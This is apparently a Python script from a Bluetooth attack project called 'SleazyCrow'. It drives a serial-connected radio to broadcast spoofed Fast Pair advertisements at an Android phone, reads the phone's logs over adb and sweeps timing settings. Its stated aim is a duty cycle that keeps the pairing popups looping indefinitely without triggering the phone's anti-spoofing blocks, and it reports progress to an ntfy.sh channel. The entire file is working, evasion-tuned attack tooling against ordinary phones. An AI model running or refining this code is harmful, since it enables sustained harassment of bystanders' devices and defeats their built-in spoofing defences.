#!/usr/bin/env python3
"""UNATTENDED equilibrium sweep for BLE Fast-Pair long-run sustain.

Finds the duty-cycle (burst/quiet/cast) at which a phone's rate/reputation accumulator fully
decays each cycle -> popups loop with NO spoofing blocks ("indefinite" per stationary phone).
Warm cache (no GMS force-stop = real-world). Escalates an ladder of configs; the first one that
runs a full WINDOW with zero blocks gets a longer CONFIRM run; if that is also clean it is declared
IDEAL and the sweep stops. Pushes progress to ntfy throughout. Robust: a failed config is reported
and the sweep continues.

Attack 0x07 (Fast Pair stable cast). Pixel-measurable. (Samsung watch-connect 0x05 is paced by the
same global firmware layer but needs a Galaxy device to validate, so it is NOT in this sweep.)
"""
import time, subprocess, serial, os, traceback

PORT = "COM22"
ADB = r"C:\Users\Timot\AppData\Local\Microsoft\WinGet\Packages\Google.PlatformTools_Microsoft.Winget.Source_8wekyb3d8bbwe\platform-tools\adb.exe"
NTFY = "ntfy.sh/gfhb-drones-48c5978f93e6d148"
LOG  = os.path.join(os.path.dirname(os.path.abspath(__file__)), "sweep_results.log")

ATTACK, DWELL, IV = 0x07, 4, 20
WINDOW  = 540          # 9 min per config
CONFIRM = 720          # 12 min confirm run for an equilibrium candidate
# (burst, quiet, cast) escalation ladder: raise quiet first, then lower burst, then shrink cast.
LADDER = [(50,30,2),(50,60,2),(50,90,2),(50,120,2),(40,120,2),(40,180,2),(30,180,1)]

def ntfy(msg, title="SleazyCrow sweep", prio=None):
    try:
        args = ["curl", "-s", "-m", "15", NTFY, "-H", f"Title: {title}", "-d", msg]
        if prio:
            args[5:5] = ["-H", f"Priority: {prio}"]
        subprocess.run(args, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception:
        pass

def logline(s):
    print(s, flush=True)
    try:
        with open(LOG, "a", encoding="utf-8") as f:
            f.write(s + "\n")
    except Exception:
        pass

def sh(*a):
    subprocess.run([ADB, *a], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

def frame(p):
    b = bytes([0xAA, 0x01, 0, 0, 1, len(p) & 0xFF, (len(p) >> 8) & 0xFF]) + p
    x = 0
    for z in b:
        x ^= z
    return b + bytes([x])

def nearby_alive():
    out = subprocess.run([ADB, "logcat", "-d", "-t", "1500"], capture_output=True, text=True,
                         errors="replace").stdout
    return out.count("NearbyDiscovery") > 3

def ensure_scanner():
    sh("shell", "input", "keyevent", "KEYCODE_WAKEUP")
    sh("shell", "wm", "dismiss-keyguard")
    sh("shell", "svc", "power", "stayon", "usb")
    sh("logcat", "-c"); time.sleep(4)
    if nearby_alive():
        return True
    sh("shell", "svc", "bluetooth", "disable"); time.sleep(3)
    sh("shell", "svc", "bluetooth", "enable");  time.sleep(10)
    sh("logcat", "-c"); time.sleep(12)
    return nearby_alive()

def serial_cmd(payloads, boot=True):
    s = serial.Serial(PORT, 115200, timeout=0.2)
    if boot:
        time.sleep(3.5)
    s.reset_input_buffer()
    for p in payloads:
        s.write(frame(p)); s.flush(); time.sleep(0.35)
    s.close()

def stop_attack():
    try:
        serial_cmd([bytes([0x78])])
    except Exception as e:
        logline(f"  (stop_attack warn: {e})")

def run_cfg(burst, quiet, cast, window):
    scan = ensure_scanner()
    serial_cmd([bytes([0x7A, IV, cast, 0, DWELL, 45, burst, quiet]), bytes([0x77, ATTACK])])
    sh("logcat", "-c")
    nb = window // 30 + 1
    bpop = [0]*nb; bblk = [0]*nb
    pops = blks = 0; first_pop = first_blk = None
    p = subprocess.Popen([ADB, "logcat", "-v", "brief"], stdout=subprocess.PIPE, text=True, errors="replace")
    t0 = time.time()
    try:
        while time.time() - t0 < window:
            line = p.stdout.readline()
            if not line:
                if time.time() - t0 >= window:
                    break
                continue
            low = line.lower()
            if "fastpair" not in low and "nearby" not in low and "halfsheet" not in low:
                continue
            el = time.time() - t0
            b = int(el // 30)
            if b >= nb:
                continue
            if "should trigger a half sheet" in low:
                pops += 1; bpop[b] += 1
                if first_pop is None: first_pop = el
            elif "spoofing" in low or "blocking" in low:
                blks += 1; bblk[b] += 1
                if first_blk is None: first_blk = el
    finally:
        p.terminate()
    stop_attack()
    return dict(scan=scan, pops=pops, blks=blks, first_pop=first_pop, first_blk=first_blk,
                bpop=bpop[:window//30], bblk=bblk[:window//30])

def main():
    open(LOG, "a", encoding="utf-8").write(f"\n===== SWEEP START {time.strftime('%Y-%m-%d %H:%M:%S')} =====\n")
    ntfy(f"Sweep START: {len(LADDER)} configs, {WINDOW//60}min each. Finding duty-cycle equilibrium.",
         prio="default")
    results = []
    ideal = None
    for i, (burst, quiet, cast) in enumerate(LADDER):
        tag = f"burst{burst}/quiet{quiet}/cast{cast}"
        try:
            logline(f"\n[{i+1}/{len(LADDER)}] {tag}  ({WINDOW//60}min)  {time.strftime('%H:%M:%S')}")
            r = run_cfg(burst, quiet, cast, WINDOW)
            verdict = "NO BLOCKS (candidate)" if r["blks"] == 0 else f"trips {r['first_blk']:.0f}s"
            logline(f"  {tag}: pops={r['pops']} ({r['pops']*60.0/WINDOW:.1f}/min) blocks={r['blks']} "
                    f"first_pop={r['first_pop']} -> {verdict}")
            logline(f"    popups/30s {r['bpop']}")
            logline(f"    blocks/30s {r['bblk']}")
            ntfy(f"[{i+1}/{len(LADDER)}] {tag}: {r['pops']} popups, {r['blks']} blocks, {verdict}")
            results.append((burst, quiet, cast, r))

            if r["blks"] == 0 and r["pops"] > 3:
                # equilibrium candidate -> longer confirm run
                logline(f"  -> CANDIDATE. Confirm run {CONFIRM//60}min at {tag}...")
                ntfy(f"Candidate {tag} clean {WINDOW//60}min. Confirming {CONFIRM//60}min...")
                time.sleep(180)  # decay before confirm
                rc = run_cfg(burst, quiet, cast, CONFIRM)
                cverd = "CLEAN" if rc["blks"] == 0 else f"tripped {rc['first_blk']:.0f}s"
                logline(f"  CONFIRM {tag}: pops={rc['pops']} blocks={rc['blks']} -> {cverd}")
                logline(f"    popups/30s {rc['bpop']}")
                logline(f"    blocks/30s {rc['bblk']}")
                if rc["blks"] == 0 and rc["pops"] > 3:
                    ideal = (burst, quiet, cast, rc)
                    logline(f"\n*** IDEAL / EQUILIBRIUM: {tag} — {rc['pops']} popups, 0 blocks over "
                            f"{CONFIRM//60}min ({rc['pops']*60.0/CONFIRM:.1f}/min) ***")
                    ntfy(f"EQUILIBRIUM FOUND: {tag} ran {CONFIRM//60}min, {rc['pops']} popups, ZERO blocks. "
                         f"Locking these params.", title="SleazyCrow IDEAL", prio="high")
                    break
                else:
                    ntfy(f"Confirm {tag} {cverd} — not indefinite, continuing ladder.")
        except Exception as e:
            logline(f"  !! config {tag} error: {e}\n{traceback.format_exc()}")
            ntfy(f"Config {tag} ERROR: {e} — continuing.", prio="high")
            try: stop_attack()
            except Exception: pass
        # adaptive reputation-decay cooldown before next config
        if i < len(LADDER) - 1 and ideal is None:
            cd = 240 if (results and results[-1][3]["blks"] > 0) else 120
            logline(f"  ...cooldown {cd}s (radio silent, reputation decay)...")
            time.sleep(cd)

    logline("\n==================== SWEEP SUMMARY ====================")
    for burst, quiet, cast, r in results:
        v = "INDEFINITE(no-block)" if r["blks"] == 0 else f"trips {r['first_blk']:.0f}s"
        logline(f"  burst{burst}/quiet{quiet}/cast{cast}: {r['pops']:>3} popups {r['blks']:>3} blocks -> {v}")
    if ideal:
        b, q, c, rc = ideal
        msg = (f"IDEAL = burst{b}/quiet{q}/cast{c}: {rc['pops']} popups, 0 blocks over {CONFIRM//60}min "
               f"({rc['pops']*60.0/CONFIRM:.1f}/min). Equilibrium reached.")
        logline("\n" + msg)
        ntfy(msg, title="SleazyCrow SWEEP DONE", prio="high")
    else:
        best = min(results, key=lambda t: (t[3]["first_blk"] or 1e9) * -1) if results else None
        if best:
            b, q, c, r = best
            msg = (f"No full equilibrium. Longest-holding = burst{b}/quiet{q}/cast{c} "
                   f"(first block {r['first_blk']:.0f}s, {r['pops']} popups). "
                   f"~6+min/phone is the practical per-phone ceiling.")
        else:
            msg = "Sweep produced no results (hardware/scanner issue?)."
        logline("\n" + msg)
        ntfy(msg, title="SleazyCrow SWEEP DONE", prio="high")

if __name__ == "__main__":
    try:
        main()
    except Exception as e:
        logline(f"FATAL: {e}\n{traceback.format_exc()}")
        ntfy(f"Sweep FATAL: {e}", prio="high")
